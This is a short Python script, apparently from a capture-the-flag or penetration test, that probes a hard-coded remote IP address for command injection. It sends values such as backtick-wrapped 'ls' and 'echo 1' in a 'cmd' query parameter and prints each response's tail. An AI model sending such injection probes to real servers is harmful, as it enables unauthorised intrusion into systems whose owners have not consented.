import urllib.request, urllib.parse, sys
T="http://211.103.180.146:34520/"
tests=[("plain","abc123"),
       ("backtick-plain","`ls`"),
       ("bt-x","x`y`"),
       ("txt-q","q"),
       ("empty",""),
       ("url-raw","echo 1"),]
for name,val in tests:
    q=urllib.parse.quote(val, safe='')
    url=T+"?cmd="+q
    try:
        r=urllib.request.urlopen(url, timeout=15)
        body=r.read().decode('utf-8','replace')
    except Exception as e:
        print(name, "ERR", e); continue
    tail=body.split("?>")[-1]
    print(f"[{name}] sent={val!r} qs={q!r} http={r.status} size={len(body)} tail={tail!r}")
